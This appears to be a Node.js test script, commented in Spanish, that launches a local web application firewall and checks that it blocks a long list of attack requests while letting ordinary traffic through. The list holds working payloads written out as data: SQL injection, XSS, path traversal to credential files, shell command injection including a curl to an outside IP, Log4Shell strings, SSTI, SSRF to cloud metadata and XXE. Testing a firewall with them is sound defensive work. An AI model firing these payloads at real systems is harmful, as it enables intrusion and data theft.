// Ataques y uso real contra un WAF local. Cada caso desde otra IP: mide la petición, no el bloqueo.
import http from 'node:http'; import { spawn } from 'node:child_process'; import { mkdtempSync, writeFileSync } from 'node:fs'; import zlib from 'node:zlib'; import { join } from 'node:path'; import { tmpdir } from 'node:os'
process.title='waf-attacks'
const dir=mkdtempSync(join(tmpdir(),'waf-bench-'))
writeFileSync(join(dir,'waf.toml'),`proxy_listen="127.0.0.1:5700"\ncheck_listen="127.0.0.1:5702"\ndata_dir="${dir}/data"\nlists="${dir}"\n[[apps]]\nid="a"\nname="A"\nhosts=["a.co"]\nupstream="127.0.0.1:5701"\nbody="block"\nflood_per_minute=3000\n`)
const known=new Set(['/','/api','/health','/v1/auth/session','/v1/users/list','/search','/chat','/upload','/login'])
http.createServer((q,r)=>{ q.resume(); q.on('end',()=>{ const p=q.url.split('?')[0]; r.writeHead(known.has(p)||/^\/v1\/sites\/icon\/a/.test(p)?200:404,{'content-type':'application/json'}); r.end('{"ok":true}') }) }).listen(5701)
const waf=spawn(process.argv[2],[join(dir,'waf.toml')],{stdio:['ignore','ignore','inherit']})
process.on('exit',()=>waf.kill())
// hasta que abra el puerto: con la máquina ocupada tarda más. Si no arranca (otro ya lo tiene), no se prueba al otro
const open=()=>new Promise(ok=>{ const q=http.get({port:5700,host:'127.0.0.1'},r=>{ r.resume(); ok(true) }); q.on('error',()=>ok(false)) })
for(let i=0;i<100&&waf.exitCode===null&&!await open();i++) await new Promise(r=>setTimeout(r,100))
await new Promise(r=>setTimeout(r,200)); if(waf.exitCode!==null) throw new Error('El WAF no arrancó')
let n=0; const ip=()=>`100.${64+(++n>>16)}.${n>>8&255}.${n&255}`
const chrome={'user-agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36','accept-language':'es','sec-fetch-mode':'cors'}
const call=(path,{method='GET',headers={},body,from=ip()}={})=>new Promise((ok,no)=>{ const q=http.request({port:5700,path,method,headers:{host:'a.co',...chrome,...headers,'x-real-ip':from}},r=>{r.resume();r.on('end',()=>ok(r.statusCode))}); q.on('error',no); Array.isArray(body)?(body.forEach(b=>q.write(b)),q.end()):q.end(body) })
const e=encodeURIComponent, J={'content-type':'application/json'}, F={'content-type':'application/x-www-form-urlencoded'}
const q=(s)=>[s,`/search?q=${e(s)}`], j=(s,h={})=>['json '+s,'/chat',{method:'POST',headers:{...J,...h},body:s.startsWith('{')&&s.includes('":')?s:JSON.stringify({q:s})}]
const inj="1' OR '1'='1", esc=(s)=>[...s].map(c=>'\\u'+c.charCodeAt(0).toString(16).padStart(4,'0')).join('')
const wide=(s)=>Buffer.from(s,'utf16le'), swap=(b)=>Buffer.from(b).swap16()
const attacks=[
 ...["1' OR '1'='1","1' or 1=1-- -","1 OR 1=1","' OR true-- ","'||'1'='1","1' AND SLEEP(5)-- -","1 AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)","1' UNION SELECT null,null-- ","1 UNION/**/SELECT/**/1,2","1'/*!50000UNION*//*!50000SELECT*/1","1' ORDER BY 5-- ","1; DROP TABLE users","1;WAITFOR DELAY '0:0:5'--","extractvalue(1,concat(0x7e,version()))","1 AND 2>1 UNION ALL SELECT 1","admin'--","1' and '1' like '1","(select*from(select(sleep(9)))a)","1' AND 1<2 AND 'a'='a","1 or pg_sleep(5)--"].map(q),
 ...['<script>alert(1)</script>','"><img src=x onerror=alert(1)>','<svg/onload=alert(1)>','javascript:alert(1)','<details open ontoggle=alert(1)>','<body onhashchange=alert(1)>','<iframe srcdoc=x>','<video onloadstart=alert(1) src=x>'].map(q),
 ...['../../../etc/passwd','..\\..\\windows\\win.ini','file:///etc/passwd','php://filter/convert.base64-encode/resource=index','....//....//etc/passwd','/proc/self/environ'].map(q),
 ...[';whoami','$(id)','`whoami`','|cat /etc/passwd',';ping -c 3 127.0.0.1;','&& nslookup x.oast.fun','${IFS}cat','; curl http://1.2.3.4/x','${jndi:ldap://x/a}','${${lower:j}ndi:ldap://x}','${${::-j}${::-n}${::-d}${::-i}:rmi://x}','{{7*7}}','${7*7}','<%= 7*7 %>',"{{''.__class__.__mro__}}",'{{config.items()}}','http://169.254.169.254/latest/meta-data/','http://metadata.google.internal/','gopher://127.0.0.1:6379/_x'].map(q),
 ['nosql url','/search?u[$ne]=1'],['proto url','/search?__proto__[a]=1'],['constructor','/search?constructor[prototype][a]=1'],['crlf','/search?u=%0d%0aSet-Cookie:%20a=1'],['doble codificación',`/search?q=${e(e(inj))}`],['hpp bueno primero',`/search?q=a&q=${e(inj)}`],['hpp malo primero',`/search?q=${e(inj)}&q=a`],
 ...['/.env','/.git/config','/wp-login.php','/actuator/env','/phpinfo.php','/backup.sql','/..%2f..%2fetc%2fpasswd','/static/..%5c..%5cwin.ini','/.aws/credentials','/server-status'].map(p=>[p,p]),
 ...['ffuf','Fuzz Faster U Fool v2.3.0','Nuclei - Open-source project (github.com/projectdiscovery/nuclei)','sqlmap/1.9#stable','ARTEX-Assessment/1.0','httpx - Open-source project (github.com/projectdiscovery/httpx)','kiterunner/1.0','Mozilla/5.0 (compatible; Nmap Scripting Engine)','() { :; }; /bin/bash -c id'].map(a=>['UA '+a,'/',{headers:{'user-agent':a}}]),
 ['jndi en Referer','/',{headers:{referer:'${jndi:ldap://x/a}'}}],['jndi en X-Api-Version','/',{headers:{'x-api-version':'${jndi:ldap://x/a}'}}],['shellshock en Referer','/',{headers:{referer:'() { :;}; echo x'}}],
 j(inj),j('{"u":{"$gt":""}}'),j('{"__proto__":{"a":1}}'),j('{"constructor":{"prototype":{"a":1}}}'),j(`{"q":"${esc(inj)}"}`),j(`{"q":"${esc('<script>')}"}`),j(`{"q":"\\u0027 or 1=1 --"}`),
 ['json x-ark','/chat',{method:'POST',headers:{'content-type':'application/json; x-ark=1'},body:JSON.stringify({q:inj})}],
 ['json trozos de 1','/chat',{method:'POST',headers:{...J,'transfer-encoding':'chunked'},body:[...JSON.stringify({q:inj})]}],
 ['json gzip','/chat',{method:'POST',headers:{...J,'content-encoding':'gzip'},body:zlib.gzipSync(JSON.stringify({q:inj}))}],
 ['json br','/chat',{method:'POST',headers:{...J,'content-encoding':'br'},body:zlib.brotliCompressSync(JSON.stringify({q:inj}))}],
 ['json deflate','/chat',{method:'POST',headers:{...J,'content-encoding':'deflate'},body:zlib.deflateSync(JSON.stringify({q:inj}))}],
 ['json utf-16le','/chat',{method:'POST',headers:{'content-type':'application/json; charset=utf-16le'},body:wide(JSON.stringify({q:inj}))}],
 ['json utf-16be','/chat',{method:'POST',headers:{'content-type':'application/json; charset=utf-16be'},body:swap(wide(JSON.stringify({q:inj})))}],
 ['json con 200 KB antes','/chat',{method:'POST',headers:J,body:JSON.stringify({a:'x'.repeat(200000),q:inj})}],
 ['form','/chat',{method:'POST',headers:F,body:'q='+e(inj)}],['form charset con comillas','/chat',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded; charset="utf-8"'},body:'q='+e(inj)}],
 ...['ibm037','ibm500'].map(c=>['form '+c,'/chat',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded; charset='+c},body:Buffer.from([0x98,0x7e,0x7d])}]),
 ...['utf-16be','utf-16le'].map(c=>['form '+c,'/chat',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded; charset='+c},body:c==='utf-16le'?wide('q='+e(inj)):swap(wide('q='+e(inj)))}]),
 ...[['b1','form-data; name="q"'],['b1','FORM-DATA ;  name = "q"']].map(([b,d])=>['multipart '+d,'/upload',{method:'POST',headers:{'content-type':`multipart/form-data; boundary="${b}"`},body:`--${b}\r\nContent-Disposition: ${d}\r\n\r\n${inj}\r\n--${b}--\r\n`}]),
 ['multipart nombre ../','/upload',{method:'POST',headers:{'content-type':'multipart/form-data; boundary=b'},body:'--b\r\nContent-Disposition: form-data; name="f"; filename="../../a.sh"\r\n\r\nx\r\n--b--\r\n'}],
 ['xxe','/chat',{method:'POST',headers:{'content-type':'application/xml'},body:'<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/hostname">]><a>&x;</a>'}],
]
const say=['La columna `id` de la tabla `pedidos`','Hola, ¿me ayudas con el pedido de ayer? Quiero 3 unidades y pago 50%','Selecciona un plan de la lista y únelo con el de Juan','It\'s 5 o\'clock and 2 = two; order by date please','"A" and "B" son iguales a "C" o no','Precio < 5000 o > 2000 and más','import time\ntime.sleep(5)\nprint("hola")','async function f(){ await sleep(100); return a || b }','class A:\n  def __init__(self): pass','ssh root@server; id=5; ls','Reunión 10/12 -- confirmar con O\'Brien','R&D | ventas; marketing & soporte','https://web.com/a?b=1&c=2#d','C:\\Users\\ana\\Documentos','file:///C:/Users/ana/foto.png','😀 ñandú "comillas" \'simples\' y (paréntesis)','El curso cuesta $100 {descuento} ${nombre}','{{nombre}}, tu cita es a las {{hora}}','redirect http://localhost:3000/callback','select the best option from the menu','drop de tabla de surf; update mi perfil','1 and 2 or 3','¿Y si 1 = uno?','Trabajo en union, select team','metadata de google','echo "hola" | grep h','on time = always','la función on() y off()','ping al cliente mañana','whoami es una canción','color=rojo;talla=M;id=33','a|id|b','cat /dev/null no','<b>hola</b> <a href="https://x.co" title="on sale">x</a>','<p style="color:red">"A" and <br>B</p>','Content-Type: explica qué es','constructor de casas y prototype','SKU-100--A','me dijo \'sí\' -- y ya']
const PNG=Buffer.concat([Buffer.from('--b\r\nContent-Disposition: form-data; name="f"; filename="foto and yo = 1.png"\r\nContent-Type: image/png\r\n\r\n'),Buffer.from("' or 1=1 -- <script> ../../"),Buffer.from('\r\n--b--\r\n')])
const real=[...say.map(q),...say.map(s=>j(s)),...say.map(s=>['form '+s,'/chat',{method:'POST',headers:F,body:'q='+e(s)}]),
 ['archivo','/upload',{method:'POST',headers:{'content-type':'multipart/form-data; boundary=b'},body:PNG}],
 ...['curl/8.7.1','python-httpx/0.28.1','axios/1.7.2','Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1','WhatsApp/2.24','facebookexternalua','MiCRM/1.0','Mozilla/5.0 (compatible; EveryTabBot/1.0)','Mozilla/5.0 (compatible; UptimeRobot/2.0)'].map(a=>['UA '+a,'/',{headers:{'user-agent':a}}]),
 ['json latin','/chat',{method:'POST',headers:{'content-type':'application/json; charset=iso-8859-1'},body:'{"a":"\xf1"}'}],['form cp1252','/chat',{method:'POST',headers:{'content-type':'application/x-www-form-urlencoded; charset=windows-1252'},body:'a=1'}],
 ['referer con consulta','/',{headers:{referer:'https://google.com/search?q=select+a+plan;b=1'}}],['svg de Illustrator','/chat',{method:'POST',headers:{'content-type':'image/svg+xml'},body:'<?xml version="1.0"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [ <!ENTITY ns_svg "http://www.w3.org/2000/svg"> ]><svg/>'}]]
const run=async(list,want)=>{ const bad=[]; for(const [name,path,o] of list){ const s=await call(path,o); if((s===403)!==want) bad.push(`${s} ${String(name).slice(0,90)}`) } return bad }
const miss=await run(attacks,true), hurt=await run(real,false)
console.log(`ataques detenidos ${attacks.length-miss.length}/${attacks.length}`); miss.forEach(m=>console.log('  PASA',m))
console.log(`uso real sin tocar ${real.length-hurt.length}/${real.length}`); hurt.forEach(m=>console.log('  DAÑA',m))
// comportamiento
const many=async(f,k,o={})=>{ const from=ip(); let i=0; for(;i<k;i++){ const s=await call(f(i),{...o,from}); if(s===403||s===429) return `frenado en ${i}` } return 'nunca frenado' }
let failed=miss.length+hurt.length
const ok=(name,got,want)=>{ if(got!==want) failed++; console.log(got===want?'ok  ':'FALLA',name,got) }
ok('ffuf disfrazado de Chrome:',await many(i=>'/x'+i.toString(36)+'q',300),'frenado en 20')
ok('persona con 60 íconos que no existen:',await many(i=>i%6?`/v1/sites/icon/z${i}.com`:`/v1/sites/icon/a${i}.com`,60),'nunca frenado')
ok('íconos, todos malos, como imagen:',await many(i=>`/v1/sites/icon/z${i}.com`,60,{headers:{'sec-fetch-dest':'image'}}),'nunca frenado')
ok('app que falla siempre en lo mismo:',await many(i=>`/v1/nada${i%4}?a=${i}`,300),'nunca frenado')
ok('cliente MCP:',await many(i=>`/.well-known/oauth-${i}`,40),'nunca frenado')
ok('código pegado en un chat 6 veces y sigue entrando:',await (async()=>{ const from=ip(); for(let i=0;i<6;i++) await call('/chat',{method:'POST',headers:J,body:JSON.stringify({q:'<script>x</script>'}),from}); return (await call('/',{from}))===200 })(),true)
waf.kill(); process.exit(failed ? 1 : 0)
